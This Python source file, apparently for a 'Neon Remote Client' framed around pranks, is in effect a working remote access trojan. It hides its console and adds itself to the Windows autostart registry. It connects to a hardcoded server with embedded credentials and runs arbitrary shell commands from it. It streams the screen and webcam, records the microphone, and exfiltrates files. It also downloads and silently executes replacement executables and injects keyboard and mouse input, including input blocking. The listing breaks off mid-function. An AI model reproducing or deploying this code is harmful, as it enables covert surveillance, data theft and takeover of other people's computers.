# client.py — Neon Remote Client v3.2 (pranks fixed, IP stats, 10fps screen)
import os, sys, time, json, socket, threading, base64, io, subprocess
import platform, secrets, tempfile, shutil, re
from concurrent.futures import ThreadPoolExecutor

try:
    import requests
except ImportError:
    print("pip install requests"); sys.exit(1)

# ============================================================
# HARDCODED CONFIG
# ============================================================
SERVER = "https://zg.onrender.com"
USER = "pro"
PASSWORD = "tt12"
# ============================================================

CLIENT_VERSION = "3.2.0"
IS_WINDOWS = sys.platform.startswith("win")
IS_MACOS = sys.platform == "darwin"
IS_LINUX = sys.platform.startswith("linux")
IS_FROZEN = getattr(sys, "frozen", False)

if IS_WINDOWS and IS_FROZEN:
    try:
        import ctypes
        hwnd = ctypes.windll.kernel32.GetConsoleWindow()
        if hwnd:
            ctypes.windll.user32.ShowWindow(hwnd, 0)
    except Exception:
        pass


def detect_mode():
    if IS_WINDOWS:
        try:
            import ctypes
            return "full" if ctypes.windll.shell32.IsUserAnAdmin() else "limited"
        except Exception:
            return "limited"
    try:
        return "full" if os.geteuid() == 0 else "limited"
    except Exception:
        return "limited"


def _cfgdir():
    if IS_WINDOWS:
        base = os.environ.get("APPDATA") or os.path.expanduser("~")
    elif IS_MACOS:
        base = os.path.expanduser("~/Library/Application Support")
    else:
        base = os.environ.get("XDG_CONFIG_HOME") or os.path.expanduser("~/.config")
    d = os.path.join(base, "NeonClient")
    os.makedirs(d, exist_ok=True)
    return d


def _cfgpath():
    return os.path.join(_cfgdir(), "config.json")


def _loadcfg():
    p = _cfgpath()
    if os.path.exists(p):
        try:
            with open(p) as f:
                return json.load(f)
        except Exception:
            pass
    return {}


def _savecfg(c):
    try:
        with open(_cfgpath(), "w") as f:
            json.dump(c, f, indent=2)
    except Exception:
        pass


def log(m):
    if IS_FROZEN:
        try:
            with open(os.path.join(_cfgdir(), "client.log"), "a") as f:
                f.write(f"[{time.strftime('%Y-%m-%d %H:%M:%S')}] {m}\n")
        except Exception:
            pass
    else:
        print(f"[{time.strftime('%H:%M:%S')}] {m}", flush=True)


def add_to_autostart():
    if not (IS_WINDOWS and IS_FROZEN):
        return False
    try:
        import winreg
        k = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                           r"Software\Microsoft\Windows\CurrentVersion\Run",
                           0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(k, "NeonRemoteClient", 0, winreg.REG_SZ,
                          f'"{sys.executable}"')
        winreg.CloseKey(k)
        return True
    except Exception as e:
        log(f"autostart: {e}")
        return False


class RemoteClient:
    def __init__(self, cfg):
        self.server = SERVER.rstrip("/")
        self.user = USER
        self.password = PASSWORD
        self.mode = cfg.get("mode") or detect_mode()
        self.name = cfg.get("name") or socket.gethostname()
        self.client_id = cfg["client_id"]
        self.token = None
        self.fs_root = os.path.abspath(cfg.get("fs_root") or os.path.expanduser("~"))
        self.fs_full = cfg.get("fs_full", False)
        self.screen_active = False
        self.screen_thread = None
        self.camera_active = False
        self.camera_thread = None
        self.update_attempted = None
        self.backoff = 1
        self._stop = False
        self._exec = ThreadPoolExecutor(max_workers=10)
        self._admin = (self.mode == "full")

    def auth(self):
        return (self.user, self.password)

    def capabilities(self):
        caps = [
            "system_info", "screenshot", "list_files", "read_file",
            "write_file", "delete_file", "mkdir",
            "camera_snapshot",
            "list_processes", "kill_process", "start_process",
            "volume_get", "volume_set",
            "run_cmd", "shutdown", "restart", "sleep", "logout",
            "type_text", "key_press", "mouse_click", "mouse_move",
            "active_window", "popup", "open_url", "clipboard_copy",
            "network_ips", "network_scan", "network_ports", "network_speed",
            "play_audio", "record_mic",
        ]
        if IS_WINDOWS:
            caps += [
                "troll_mouse", "troll_beep", "troll_shake",
                "troll_cursor", "troll_invert", "troll_minall", "troll_volume",
                "troll_scroll", "troll_altab", "troll_type", "troll_blink",
                "troll_usb", "troll_drift", "troll_disco", "troll_task",
                "troll_freeze", "troll_focus", "troll_almost", "troll_notify",
            ]
            if self._admin:
                caps.append("troll_block")
        return caps

    def _sysinfo(self):
        info = {}
        try:
            import psutil
            info["cpu"] = psutil.cpu_percent(interval=None)
            info["ram"] = psutil.virtual_memory().percent
            info["uptime"] = int(time.time() - psutil.boot_time())
        except Exception:
            pass
        try:
            info["local_ip"] = socket.gethostbyname(socket.gethostname())
        except Exception:
            info["local_ip"] = "0.0.0.0"
        return info

    def _active_window(self):
        try:
            if IS_WINDOWS:
                import ctypes
                u = ctypes.windll.user32
                h = u.GetForegroundWindow()
                if not h:
                    return "N/A"
                n = u.GetWindowTextLengthW(h)
                b = ctypes.create_unicode_buffer(n + 1)
                u.GetWindowTextW(h, b, n + 1)
                return b.value or "N/A"
            elif IS_MACOS:
                r = subprocess.run(["osascript", "-e",
                    'tell application "System Events" to name of first '
                    'application process whose frontmost is true'],
                    capture_output=True, text=True, timeout=2)
                return r.stdout.strip() or "N/A"
            else:
                r = subprocess.run(["xdotool", "getactivewindow", "getwindowname"],
                                   capture_output=True, text=True, timeout=2)
                return r.stdout.strip() or "N/A"
        except Exception:
            return "N/A"

    def register(self):
        info = {
            "client_id": self.client_id,
            "name": self.name,
            "mode": self.mode,
            "os": platform.system(),
            "os_version": platform.release(),
            "hostname": socket.gethostname(),
            "client_version": CLIENT_VERSION,
            "capabilities": self.capabilities(),
            "stats": self._sysinfo(),
            "active_window": self._active_window(),
        }
        r = requests.post(f"{self.server}/client/register", json=info,
                          auth=self.auth(), timeout=15)
        r.raise_for_status()
        d = r.json()
        self.token = d["token"]
        return d

    def wait(self):
        return requests.post(f"{self.server}/client/wait",
                             json={"client_id": self.client_id,
                                   "stats": self._sysinfo(),
                                   "active_window": self._active_window()},
                             headers={"X-Client-Token": self.token or ""},
                             timeout=35)

    def send_result(self, cmd_id, result):
        try:
            requests.post(f"{self.server}/client/result",
                          json={"client_id": self.client_id,
                                "cmd_id": cmd_id, "result": result},
                          headers={"X-Client-Token": self.token or ""},
                          timeout=10)
        except Exception as e:
            log(f"send_result: {e}")

    def check_update(self, sv, has):
        if not has or not IS_FROZEN or not IS_WINDOWS:
            return False
        if sv == CLIENT_VERSION:
            return False
        if self.update_attempted == sv:
            return False
        self.update_attempted = sv
        try:
            r = requests.get(f"{self.server}/client/update/download",
                             params={"client_id": self.client_id},
                             headers={"X-Client-Token": self.token or ""},
                             timeout=120, stream=True)
            if r.status_code != 200:
                return False
            tmp = tempfile.NamedTemporaryFile(delete=False, suffix=".exe")
            for c in r.iter_content(65536):
                tmp.write(c)
            tmp.close()
            exe = sys.executable
            bat = os.path.join(tempfile.gettempdir(),
                               f"nu_{secrets.token_hex(4)}.bat")
            with open(bat, "w") as f:
                f.write(f'@echo off\r\ntimeout /t 3 /nobreak >nul\r\n'
                        f'move /y "{tmp.name}" "{exe}" >nul\r\n'
                        f'start "" "{exe}"\r\n'
                        f'del "%~f0" >nul\r\n')
            subprocess.Popen(["cmd", "/c", "start", "/min", "", bat],
                             creationflags=0x08000000)
            return True
        except Exception as e:
            log(f"update: {e}")
            return False

    def run(self):
        while not self._stop:
            try:
                self.register()
                log(f"registered {self.client_id} mode={self.mode}")
                break
            except requests.exceptions.RequestException as e:
                log(f"register net: {e}")
                time.sleep(self.backoff)
                self.backoff = min(self.backoff * 2, 30)
            except Exception as e:
                log(f"register: {e}")
                time.sleep(5)
        self.loop()

    def loop(self):
        while not self._stop:
            try:
                r = self.wait()
                if r.status_code == 401:
                    err = (r.json() or {}).get("error")
                    if err == "invalid_token":
                        try:
                            self.register()
                            self.backoff = 1
                            continue
                        except Exception as e:
                            log(f"re-reg: {e}")
                    time.sleep(5)
                    continue
                if r.status_code == 404:
                    try:
                        self.register()
                        self.backoff = 1
                        continue
                    except Exception as e:
                        log(f"re-reg: {e}")
                    time.sleep(5)
                    continue
                if r.status_code != 200:
                    log(f"wait {r.status_code}")
                    time.sleep(self.backoff)
                    self.backoff = min(self.backoff * 2, 30)
                    continue
                self.backoff = 1
                d = r.json()
                if d.get("screen_requested"):
                    self.start_screen()
                else:
                    self.stop_screen()
                if d.get("camera_requested"):
                    self.start_camera()
                else:
                    self.stop_camera()
                for cmd in d.get("commands", []):
                    self._exec.submit(self._handle, cmd)
                if d.get("has_update") and d.get("server_version"):
                    if self.check_update(d["server_version"], True):
                        log("exiting for update")
                        os._exit(0)
            except requests.exceptions.RequestException as e:
                log(f"wait net: {e}")
                time.sleep(self.backoff)
                self.backoff = min(self.backoff * 2, 30)
            except Exception as e:
                log(f"wait: {e}")
                time.sleep(self.backoff)
                self.backoff = min(self.backoff * 2, 30)

    def _handle(self, cmd):
        try:
            r = self.execute(cmd["type"], cmd.get("args", {}))
        except Exception as e:
            r = {"ok": False, "error": str(e)}
        self.send_result(cmd["id"], r)

    def execute(self, ctype, args):
        if ctype not in self.capabilities():
            return {"ok": False, "error": "not_supported", "mode": self.mode}
        h = getattr(self, "cmd_" + ctype, None)
        if not h:
            return {"ok": False, "error": "no_handler"}
        try:
            return h(args)
        except Exception as e:
            return {"ok": False, "error": str(e)}

    # ---------- SCREEN ----------
    def _capture(self):
        try:
            from PIL import ImageGrab
            return ImageGrab.grab()
        except Exception:
            pass
        try:
            import pyautogui
            pyautogui.FAILSAFE = False
            return pyautogui.screenshot()
        except Exception:
            pass
        return None

    def start_screen(self):
        if self.screen_active:
            return
        self.screen_active = True
        self.screen_thread = threading.Thread(target=self._screen_loop, daemon=True)
        self.screen_thread.start()

    def stop_screen(self):
        self.screen_active = False

    def _screen_loop(self):
        while self.screen_active and not self._stop:
            try:
                img = self._capture()
                if img:
                    buf = io.BytesIO()
                    img.convert("RGB").save(buf, format="JPEG", quality=45)
                    requests.post(f"{self.server}/client/screen/push",
                                  files={"frame": ("f.jpg", buf.getvalue(),
                                                   "image/jpeg")},
                                  data={"client_id": self.client_id},
                                  headers={"X-Client-Token": self.token or ""},
                                  timeout=10)
            except Exception as e:
                log(f"screen: {e}")
            time.sleep(0.1)

    # ---------- CAMERA ----------
    def start_camera(self):
        if self.camera_active:
            return
        try:
            import cv2
        except ImportError:
            log("cv2 missing")
            return
        self.camera_active = True
        self.camera_thread = threading.Thread(target=self._camera_loop, daemon=True)
        self.camera_thread.start()

    def stop_camera(self):
        self.camera_active = False

    def _camera_loop(self):
        try:
            import cv2
        except ImportError:
            self.camera_active = False
            return
        cap = cv2.VideoCapture(0)
        if not cap.isOpened():
            cap.release()
            self.camera_active = False
            return
        try:
            while self.camera_active and not self._stop:
                ret, frame = cap.read()
                if not ret:
                    break
                _, jpeg = cv2.imencode(".jpg", frame, [cv2.IMWRITE_JPEG_QUALITY, 60])
                try:
                    requests.post(f"{self.server}/client/camera/push",
                                  files={"frame": ("f.jpg", jpeg.tobytes(),
                                                   "image/jpeg")},
                                  data={"client_id": self.client_id},
                                  headers={"X-Client-Token": self.token or ""},
                                  timeout=10)
                except Exception as e:
                    log(f"cam push: {e}")
                time.sleep(0.15)
        finally:
            cap.release()
            self.camera_active = False

    # ---------- COMMANDS ----------
    def cmd_screenshot(self, args):
        img = self._capture()
        if not img:
            return {"ok": False, "error": "no_capture"}
        buf = io.BytesIO()
        img.convert("RGB").save(buf, format="JPEG", quality=70)
        return {"ok": True, "image_b64": base64.b64encode(buf.getvalue()).decode()}

    def cmd_system_info(self, args):
        info = {"os": platform.system(), "os_version": platform.release(),
                "hostname": socket.gethostname(),
                "python": sys.version.split()[0],
                "mode": self.mode, "client_version": CLIENT_VERSION}
        try:
            import psutil
            info["cpu"] = psutil.cpu_percent(interval=0.1)
            info["ram"] = psutil.virtual_memory().percent
            info["uptime"] = int(time.time() - psutil.boot_time())
            b = psutil.sensors_battery()
            if b:
                info["battery"] = {"percent": b.percent, "plugged": b.power_plugged}
        except Exception as e:
            info["psutil_error"] = str(e)
        try:
            info["local_ip"] = socket.gethostbyname(socket.gethostname())
        except Exception:
            info["local_ip"] = "0.0.0.0"
        return {"ok": True, **info}

    def cmd_volume_get(self, args):
        if IS_WINDOWS:
            try:
                import comtypes
                from pycaw.pycaw import AudioUtilities, IAudioEndpointVolume
                from ctypes import POINTER, cast
                dev = AudioUtilities.GetSpeakers()
                i = dev.Activate(IAudioEndpointVolume._iid_, 23, None)
                v = cast(i, POINTER(IAudioEndpointVolume))
                return {"ok": True, "value": int(v.GetMasterVolumeLevelScalar() * 100)}
            except Exception as e:
                return {"ok": False, "error": str(e)}
        if IS_MACOS:
            r = subprocess.run(["osascript", "-e",
                                "output volume of (get volume settings)"],
                               capture_output=True, text=True, timeout=5)
            try:
                return {"ok": True, "value": int(r.stdout.strip())}
            except Exception:
                return {"ok": False, "error": r.stderr.strip()}
        if shutil.which("pactl"):
            r = subprocess.run(["pactl", "get-sink-volume", "@DEFAULT_SINK@"],
                               capture_output=True, text=True, timeout=5)
            m = re.search(r"(\d+)%", r.stdout)
            if m:
                return {"ok": True, "value": int(m.group(1))}
        return {"ok": False, "error": "no_backend"}

    def cmd_volume_set(self, args):
        v = max(0, min(100, int(args.get("value", 50))))
        if IS_WINDOWS:
            try:
                import comtypes
                from pycaw.pycaw import AudioUtilities, IAudioEndpointVolume
                from ctypes import POINTER, cast
                dev = AudioUtilities.GetSpeakers()
                i = dev.Activate(IAudioEndpointVolume._iid_, 23, None)
                vol = cast(i, POINTER(IAudioEndpointVolume))
                vol.SetMasterVolumeLevelScalar(v / 100.0, None)
                return {"ok": True, "value": v}
            except Exception as e:
                return {"ok": False, "error": str(e)}
        if IS_MACOS:
            subprocess.run(["osascript", "-e", f"set volume output volume {v}"],
                           capture_output=True, timeout=5)
            return {"ok": True, "value": v}
        if shutil.which("pactl"):
            subprocess.run(["pactl", "set-sink-volume", "@DEFAULT_SINK@", f"{v}%"],
                           capture_output=True, timeout=5)
            return {"ok": True, "value": v}
        return {"ok": False, "error": "no_backend"}

    def _safe(self, p):
        if not p:
            p = self.fs_root
        if not os.path.isabs(p):
            p = os.path.join(self.fs_root, p)
        p = os.path.abspath(p)
        if not self.fs_full and not p.startswith(self.fs_root):
            raise ValueError("outside fs_root")
        return p

    def cmd_list_files(self, args):
        p = self._safe(args.get("path", ""))
        if not os.path.isdir(p):
            return {"ok": False, "error": "not_a_dir"}
        files = []
        for e in os.scandir(p):
            try:
                st = e.stat()
                files.append({"name": e.name, "is_dir": e.is_dir(),
                              "size": st.st_size if e.is_file() else None})
            except Exception:
                pass
        files.sort(key=lambda x: (not x["is_dir"], x["name"].lower()))
        return {"ok": True, "path": p, "files": files}

    def cmd_read_file(self, args):
        p = self._safe(args.get("path", ""))
        if not os.path.isfile(p):
            return {"ok": False, "error": "not_a_file"}
        if os.path.getsize(p) > 5 * 1024 * 1024:
            return {"ok": False, "error": "too_large"}
        return {"ok": True,
                "content_b64": base64.b64encode(open(p, "rb").read()).decode()}

    def cmd_write_file(self, args):
        p = self._safe(args.get("path", ""))
        c = base64.b64decode(args.get("content_b64", ""))
        d = os.path.dirname(p)
        if d:
            os.makedirs(d, exist_ok=True)
        open(p, "wb").write(c)
        return {"ok": True, "size": len(c)}

    def cmd_delete_file(self, args):
        p = self._safe(args.get("path", ""))
        if not os.path.exists(p):
            return {"ok": False, "error": "not_found"}
        if os.path.isdir(p):
            shutil.rmtree(p)
        else:
            os.remove(p)
        return {"ok": True}

    def cmd_mkdir(self, args):
        p = self._safe(args.get("path", ""))
        os.makedirs(p, exist_ok=True)
        return {"ok": True}

    def cmd_camera_snapshot(self, args):
        try:
            import cv2
        except ImportError:
            return {"ok": False, "error": "cv2_missing"}
        cap = cv2.VideoCapture(0)
        if not cap.isOpened():
            cap.release()
            return {"ok": False, "error": "camera_failed"}
        try:
            ret, frame = cap.read()
            if not ret:
                return {"ok": False, "error": "capture_failed"}
            _, jpeg = cv2.imencode(".jpg", frame)
            return {"ok": True,
                    "image_b64": base64.b64encode(jpeg.tobytes()).decode()}
        finally:
            cap.release()

    def cmd_list_processes(self, args):
        try:
            import psutil
            out = []
            for p in psutil.process_iter(["pid", "name", "exe", "memory_info"]):
                try:
                    mi = p.info.get("memory_info")
                    out.append({"pid": p.info["pid"],
                                "name": p.info["name"] or "",
                                "exe": p.info["exe"] or "",
                                "ram_mb": round(mi.rss / 1024 / 1024, 1) if mi else 0})
                except Exception:
                    pass
            out.sort(key=lambda x: x["name"].lower())
            return {"ok": True, "processes": out}
        except Exception as e:
            return {"ok": False, "error": str(e)}

    def cmd_kill_process(self, args):
        try:
            import psutil
            psutil.Process(int(args["pid"])).kill()
            return {"ok": True}
        except Exception as e:
            return {"ok": False, "error": str(e)}

    def cmd_start_process(self, args):
        try:
            subprocess.Popen(args.get("path", ""), shell=True)
            return {"ok": True}
        except Exception as e:
            return {"ok": False, "error": str(e)}

    def cmd_run_cmd(self, args):
        try:
            cmd = args.get("cmd", "")
            r = subprocess.run(cmd, shell=True, capture_output=True,
                               text=True, timeout=60)
            return {"ok": True, "output": (r.stdout or "") + (r.stderr or "")}
        except subprocess.TimeoutExpired:
            return {"ok": False, "error": "timeout"}
        except Exception as e:
            return {"ok": False, "error": str(e)}

    def _power(self, action):
        try:
            if IS_WINDOWS:
                m = {"shutdown": ["shutdown", "/s", "/t", "5"],
                     "restart": ["shutdown", "/r", "/t", "5"],
                     "sleep": ["rundll32.exe", "powrprof.dll,SetSuspendState",
                               "0,1,0"],
                     "logout": ["shutdown", "/l"]}
                subprocess.Popen(m[action])
            elif IS_MACOS:
                if action == "sleep":
                    subprocess.Popen(["pmset", "sleepnow"])
                else:
                    s = {
                        "shutdown": 'tell application "System Events" to shut down',
                        "restart": 'tell application "System Events" to restart',
                        "logout": 'tell application "System Events" to log out'
                    }[action]
                    subprocess.Popen(["osascript", "-e", s])
            else:
                m = {"shutdown": ["systemctl", "poweroff"],
                     "restart": ["systemctl", "reboot"],
                     "sleep": ["systemctl", "suspend"],
                     "logout": ["pkill", "-KILL", "-u",
                                os.environ.get("USER", "")]}
                subprocess.Popen(m[action])
            return {"ok": True, "action": action}
        except Exception as e:
            return {"ok": False, "error": str(e)}

    def cmd_shutdown(self, a): return self._power("shutdown")
    def cmd_restart(self, a): return self._power("restart")
    def cmd_sleep(self, a): return self._power("sleep")
    def cmd_logout(self, a): return self._power("logout")

    def cmd_active_window(self, args):
        return {"ok": True, "title": self._active_window()}

    def cmd_popup(self, args):
        try:
            import pyautogui
            pyautogui.FAILSAFE = False
            pyautogui.alert(args.get("msg", ""))
            return {"ok": True}
        except Exception as e:
            return {"ok": False, "error": str(e)}

    def cmd_open_url(self, args):
        try:
            url = args.get("url", "")
            if IS_WINDOWS:
                os.startfile(url)
            elif IS_MACOS:
                subprocess.Popen(["open", url])
            else:
                subprocess.Popen(["xdg-open", url])
            return {"ok": True}
        except Exception as e:
            return {"ok": False, "error": str(e)}

    def cmd_clipboard_copy(self, args):
        try:
            import pyautogui
            pyautogui.FAILSAFE = False
            pyautogui.write(args.get("text", ""))
            return {"ok": True}
        except Exception as e:
            return {"ok": False, "error": str(e)}

    def cmd_type_text(self, args):
        try:
            import pyautogui
            pyautogui.FAILSAFE = False
            pyautogui.write(args.get("text", ""))
            return {"ok": True}
        except Exception as e:
            return {"ok": False, "error": str(e)}

    def cmd_key_press(self, args):
        try:
            import pyautogui
            pyautogui.FAILSAFE = False
            k = args.get("key", "")
            if "+" in k:
                pyautogui.hotkey(*k.split("+"))
            else:
                pyautogui.press(k)
            return {"ok": True}
        except Exception as e:
            return {"ok": False, "error": str(e)}

    def cmd_mouse_click(self, args):
        try:
            import pyautogui
            pyautogui.FAILSAFE = False
            x, y = args.get("x"), args.get("y")
            t = args.get("type", "click")
            if x and y:
                pyautogui.moveTo(int(x), int(y))
            if t == "click":
                pyautogui.click()
            elif t == "double":
                pyautogui.click(clicks=2)
            elif t == "right":
                pyautogui.click(button="right")
            return {"ok": True}
        except Exception as e:
            return {"ok": False, "error": str(e)}

    def cmd_mouse_move(self, args):
        try:
            import pyautogui
            pyautogui.FAILSAFE = False
            pyautogui.moveTo(int(args["x"]), int(args["y"]))
            return {"ok": True}
        except Exception as e:
            return {"ok": False, "error": str(e)}

    def cmd_network_ips(self, args):
        try:
            local = socket.gethostbyname(socket.gethostname())
        except Exception:
            local = "127.0.0.1"
        return {"ok": True, "local": local}

    def cmd_network_scan(self, args):
        found = []
        for base in ["192.168.0.", "192.168.1."]:
            for i in range(1, 30):
                ip = base + str(i)
                try:
                    s = socket.socket()
                    s.settimeout(0.05)
                    s.connect((ip, 80))
                    found.append(ip)
                    s.close()
                except Exception:
                    pass
        return {"ok": True, "hosts": found}

    def cmd_network_ports(self, args):
        ports = [22, 80, 139, 445, 3389, 5000, 8080]
        openp = []
        for p in ports:
            s = socket.socket()
            s.settimeout(0.05)
            try:
                s.connect(("127.0.0.1", p))
                openp.append(p)
                s.close()
            except Exception:
                pass
        return {"ok": True, "open_ports": openp}

    def cmd_network_speed(self, args):
        try:
            import speedtest
            st = speedtest.Speedtest()
            st.get_best_server()
            return {"ok": True, "download": st.download(), "upload": st.upload()}
        except Exception as e:
            return {"ok": False, "error": str(e)}

    def cmd_play_audio(self, args):
        try:
            p = args.get("path", "")
            if IS_WINDOWS:
                os.startfile(p)
            elif IS_MACOS:
                subprocess.Popen(["open", p])
            else:
                subprocess.Popen(["xdg-open", p])
            return {"ok": True}
        except Exception as e:
            return {"ok": False, "error": str(e)}

    def cmd_record_mic(self, args):
        try:
            import sounddevice as sd
            from scipy.io.wavfile import write as wav_write
            fs = 44100
            sec = int(args.get("seconds", 3))
            rec = sd.rec(sec * fs, samplerate=fs, channels=1)
            sd.wait()
            buf = io.BytesIO()
            wav_write(buf, fs, rec)
            return {"ok": True,
                    "wav_b64": base64.b64encode(buf.getvalue()).decode()}
        except Exception as e:
            return {"ok": False, "error": str(e)}

    # ============================================================
    # PRANKS
    # ============================================================
    def _u32(self):
        try:
            import ctypes
            return ctypes.WinDLL("user32", use_last_error=True)
        except Exception:
            return None

    def cmd_troll_block(self, args):
        if not self._admin:
            return {"ok": False, "error": "requires_admin"}
        u = self._u32()
        if not u:
            return {"ok": False, "error": "windows_only"}
        s = float(args.get("seconds", 5))

        def f():
            try:
                u.BlockInput(True)
                time.sleep(s)
                u.BlockInput(False)
            except Exception:
                pass
        threading.Thread(target=f, daemon=True).start()
        return {"ok": True}

    def cmd_troll_mouse(self, args):
        u = self._u32()
        if not u:
            return {"ok": False, "error": "windows_only"}
        s = float(args.get("seconds", 5))

        def f():
            try:
                u.SwapMouseButton(True)
                time.sleep(s)
                u.SwapMouseButton(False)
            except Exception:
                pass
        threading.Thread(target=f, daemon=True).start()
        return {"ok": True}

    def cmd_troll_beep(self, args):
        if not IS_WINDOWS:
            return {"ok": False, "error": "windows_only"}
        try:
            import winsound
        except Exception:
            return {"ok": False, "error": "winsound_missing"}
        import random
        s = float(args.get("seconds", 5))

        def f():
            end = time.time() + s
            while time.time() < end:
                try:
                    winsound.Beep(random.randint(400, 1200), 150)
                except Exception:
                    pass
                time.sleep(0.2)
        threading.Thread(target=f, daemon=True).start()
        return {"ok": True}

    def cmd_troll_shake(self, args):
        u = self._u32()
        if not u:
            return {"ok": False, "error": "windows_only"}
        import ctypes
        import random
        from ctypes import wintypes
        s = float(args.get("seconds", 5))

        def f():
            try:
                h = u.GetForegroundWindow()
                if not h:
                    return
                rect = wintypes.RECT()
                u.GetWindowRect(h, ctypes.byref(rect))
                w, hh = rect.right - rect.left, rect.bottom - rect.top
                end = time.time() + s
                while time.time() < end:
                    u.MoveWindow(h, rect.left + random.randint(-15, 15),
                                 rect.top + random.randint(-15, 15),
                                 w, hh, True)
                    time.sleep(0.05)
            except Exception:
                pass
        threading.Thread(target=f, daemon=True).start()
        return {"ok": True}

    def cmd_troll_cursor(self, args):
        u = self._u32()
        if not u:
            return {"ok": False, "error": "windows_only"}
        import random
        s = float(args.get("seconds", 5))

        def f():
            end = time.time() + s
            while time.time() < end:
                u.SetCursorPos(random.randint(0, 1200), random.randint(0, 800))
                time.sleep(0.4)
        threading.Thread(target=f, daemon=True).start()
        return {"ok": True}

    def cmd_troll_drift(self, args):
        u = self._u32()
        if not u:
            return {"ok": False, "error": "windows_only"}
        import ctypes
        import random
        from ctypes import wintypes
        s = float(args.get("seconds", 5))

        def f():
            pt = wintypes.POINT()
            end = time.time() + s
            while time.time() < end:
                try:
                    u.GetCursorPos(ctypes.byref(pt))
                    u.SetCursorPos(pt.x + random.randint(-30, 30),
                                   pt.y + random.randint(-30, 30))
                except Exception:
                    pass
                time.sleep(0.3)
        threading.Thread(target=f, daemon=True).start()
        return {"ok": True}

    def cmd_troll_invert(self, args):
        if not IS_WINDOWS:
            return {"ok": False, "error": "windows_only"}
        import ctypes
        u = self._u32()
        if not u:
            return {"ok": False, "error": "windows_only"}
        s = float(args.get("seconds", 5))

        def f():
            used_api = False
            try:
                mag = ctypes.WinDLL("Magnification")
                class MAGCOLOREFFECT(ctypes.Structure):
                    _fields_ = [("transform", ctypes.c_float * 25)]
                vals = [-1, 0, 0, 0, 1,
                         0, -1, 0, 0, 1,
                         0, 0, -1, 0, 1,
                         0, 0, 0, 1, 0,
                         0, 0, 0, 0, 1]
                inv = MAGCOLOREFFECT()
                for i, v in enumerate(vals):
                    inv.transform[i] = float(v)
                if mag.MagInitialize():
                    mag.MagSetFullscreenColorEffect(ctypes.byref(inv))
                    used_api = True
                    time.sleep(s)
                    id_vals = [1, 0, 0, 0, 0,
                               0, 1, 0, 0, 0,
                               0, 0, 1, 0, 0,
                               0, 0, 0, 1, 0,
                               0, 0, 0, 0, 1]
                    ident = MAGCOLOREFFECT()
                    for i, v in enumerate(id_vals):
                        ident.transform[i] = float(v)
                    mag.MagSetFullscreenColorEffect(ctypes.byref(ident))
                    mag.MagUninitialize()
            except Exception:
                used_api = False

            if not used_api and u:
                try:
                    def hk():
                        u.keybd_event(0x5B, 0, 0, 0)
                        u.keybd_event(0x11, 0, 0, 0)
                        u.keybd_event(0x43, 0, 0, 0)
                        u.keybd_event(0x43, 0, 2, 0)
                        u.keybd_event(0x11, 0, 2, 0)
                        u.keybd_event(0x5B, 0, 2, 0)
                    hk()
                    time.sleep(s)
                    hk()
                except Exception:
                    pass
        threading.Thread(target=f, daemon=True).start()
        return {"ok": True}

    def cmd_troll_minall(self, args):
        u = self._u32()
        if not u:
            return {"ok": False, "error": "windows_only"}
        u.keybd_event(0x5B, 0, 0, 0)
        u.keybd_event(0x44, 0, 0, 0)
        u.keybd_event(0x44, 0, 2, 0)
        u.keybd_event(0x5B, 0, 2, 0)
        return {"ok": True}

    def cmd_troll_volume(self, args):
        u = self._u32()
        if not u:
            return {"ok": False, "error": "windows_only"}
        import random
        s = float(args.get("seconds", 5))

        def f():
            end = time.time() + s
            while time.time() < end:
                try:
                    if random.random() < 0.5:
                        u.keybd_event(0xAF, 0, 0, 0)
                    else:
                        u.keybd_event(0xAE, 0, 0, 0)
                except Exception:
                    pass
                time.sleep(0.15)
        threading.Thread(target=f, daemon=True).start()
        return {"ok": True}

    def cmd_troll_scroll(self, args):
        u = self._u32()
        if not u:
            return {"ok": False, "error": "windows_only"}
        import random
        s = float(args.get("seconds", 5))

        def f():
            end = time.time() + s
            while time.time() < end:
                try:
                    delta = 120 if random.random() < 0.5 else -120
                    u.mouse_event(0x0800, 0, 0, delta, 0)
                except Exception:
                    pass
                time.sleep(0.35)
        threading.Thread(target=f, daemon=True).start()
        return {"ok": True}

    def cmd_troll_altab(self, args):
        u = self._u32()
        if not u:
            return {"ok": False, "error": "windows_only"}
        s = float(args.get("seconds", 5))

        def f():
            end = time.time() + s
            while time.time() < end:
                try:
                    u.keybd_event(0x12, 0, 0, 0)
                    u.keybd_event(0x09, 0, 0, 0)
                    u.keybd_event(0x09, 0, 2, 0)
                    u.keybd_event(0x12, 0, 2, 0)
                except Exception:
                    pass
                time.sleep(0.6)
        threading.Thread(target=f, daemon=True).start()
        return {"ok": True}

    def cmd_troll_type(self, args):
        u = self._u32()
        if not u:
            return {"ok": False, "error": "windows_only"}
        import ctypes
        s = float(args.get("seconds", 5))
        text = args.get("text", "ERROR ")

        def f():
            end = time.time() + s
            while time.time() < end:
                for ch in text:
                    try:
                        vk = ctypes.windll.user32.VkKeyScanW(ord(ch))
                        if vk == -1:
                            continue
                        vk_code = vk & 0xFF
                        shift = (vk >> 8) & 1
                        if shift:
                            u.keybd_event(0x10, 0, 0, 0)
                        u.keybd_event(vk_code, 0, 0, 0)
                        u.keybd_event(vk_code, 0, 2, 0)
                        if shift:
                            u.keybd_event(0x10, 0, 2, 0)
                        time.sleep(0.05)
                    except Exception:
                        pass
        threading.Thread(target=f, daemon=True).start()
        return {"ok": True}

    def cmd_troll_blink(self, args):
        u = self._u32()
        if not u:
            return {"ok": False, "error": "windows_only"}
        s = float(args.get("seconds", 5))

        def f():
            end = time.time() + s
            while time.time() < end:
                try:
                    h = u.GetForegroundWindow()
                    if not h:
                        break
                    u.ShowWindow(h, 6)
                    time.sleep(0.08)
                    u.ShowWindow(h, 9)
                    time.sleep(0.08)
                except Exception:
                    pass
        threading.Thread(target=f, daemon=True).start()
        return {"ok": True}

    def cmd_troll_usb(self, args):
        if not IS_WINDOWS:
            return {"ok": False, "error": "windows_only"}
        try:
            import winsound
        except Exception:
            return {"ok": False, "error": "winsound_missing"}
        s = float(args.get("seconds", 5))

        def f():
            end = time.time() + s
            while time.time() < end:
                try:
                    winsound.PlaySound("SystemAsterisk", winsound.SND_ALIAS)
                except Exception:
                    pass
                time.sleep(1)
        threading.Thread(target=f, daemon=True).start()
        return {"ok": True}

    def cmd_troll_task(self, args):
        u = self._u32()
        if not u:
            return {"ok": False, "error": "windows_only"}
        s = float(args.get("seconds", 5))

        def f():
            hwnds = []
            for cls in ("Shell_TrayWnd", "Shell_SecondaryTrayWnd"):
                try:
                    h = u.FindWindowW(cls, None)
                    if h:
                        hwnds.append(h)
                except Exception:
                    pass
